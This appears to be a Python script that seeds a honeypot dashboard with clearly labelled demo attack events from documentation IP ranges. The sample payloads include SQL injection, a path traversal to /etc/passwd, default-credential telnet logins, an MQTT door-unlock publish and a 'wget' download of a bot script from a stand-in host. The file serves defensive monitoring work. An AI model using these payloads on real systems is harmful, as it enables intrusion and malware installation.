"""DEMO DATA ONLY. Submits clearly labelled sample events to a running
backend so the dashboard has something to show before a board is connected.

Every event uses node_id "DEMO-SEED" and source addresses from the
documentation ranges (192.0.2.0/24, 198.51.100.0/24), so demo records can
never be mistaken for captured traffic. Do not run against a database that
holds real captures you intend to present as evidence.

    python -m scripts.seed_demo_data --url http://127.0.0.1:8000
"""
from __future__ import annotations

import argparse
import json
import os
import urllib.request

EVENTS = [
    ("192.0.2.10", "HTTP", "http", "/admin/login", "POST", "username=admin&password_len=5"),
    ("192.0.2.10", "HTTP", "http", "/search", "GET", "query=q=%27%20OR%201%3D1--"),
    ("192.0.2.44", "HTTP", "http", "/cgi-bin/status", "GET", "query=file=../../etc/passwd"),
    ("198.51.100.7", "TELNET", "telnet", "telnet/login", "LOGIN", "attempt=1&result=rejected&username=root&password_len=4"),
    ("198.51.100.7", "TELNET", "telnet", "telnet/login", "LOGIN", "attempt=2&result=accepted&username=admin&password_len=5"),
    ("198.51.100.7", "TELNET", "telnet", "telnet/command", "COMMAND", "wget http://198.51.100.99/bot.sh"),
    ("192.0.2.80", "MQTT", "mqtt", "mqtt/connect", "CONNECT", "result=accepted&level=4&clean=1&keepalive=60&client_id=scanner"),
    ("192.0.2.80", "MQTT", "mqtt", "#", "SUBSCRIBE", "filters=#"),
    ("192.0.2.80", "MQTT", "mqtt", "home/door/cmd", "PUBLISH", "qos=0&retain=0&len=6&data=unlock"),
    ("192.0.2.200", "MQTT", "mqtt", "mqtt/violation", "MALFORMED", "reason=not_mqtt&data=GET / HTTP/1.1"),
]


def main() -> None:
    parser = argparse.ArgumentParser(description="Seed clearly labelled demo events")
    parser.add_argument("--url", default="http://127.0.0.1:8000")
    args = parser.parse_args()
    token = os.environ.get("HONEYGUARD_DEVICE_TOKEN", "")
    for i, (ip, protocol, service, endpoint, method, payload) in enumerate(EVENTS):
        body = json.dumps({
            "node_id": "DEMO-SEED", "source_ip": ip, "protocol": protocol,
            "service": service, "endpoint": endpoint, "method": method,
            "payload": payload, "event_id": f"demo-{i}"}).encode()
        request = urllib.request.Request(
            args.url.rstrip("/") + "/attacks", data=body, method="POST",
            headers={"Content-Type": "application/json",
                     **({"X-Device-Token": token} if token else {})})
        with urllib.request.urlopen(request, timeout=10) as response:
            record = json.loads(response.read())
        print(f"{response.status} id={record['id']} {protocol:<6} "
              f"{record['attack_type']} (risk {record['risk_score']})")
    print("Demo events use node_id DEMO-SEED. Running this twice adds nothing.")


if __name__ == "__main__":
    main()
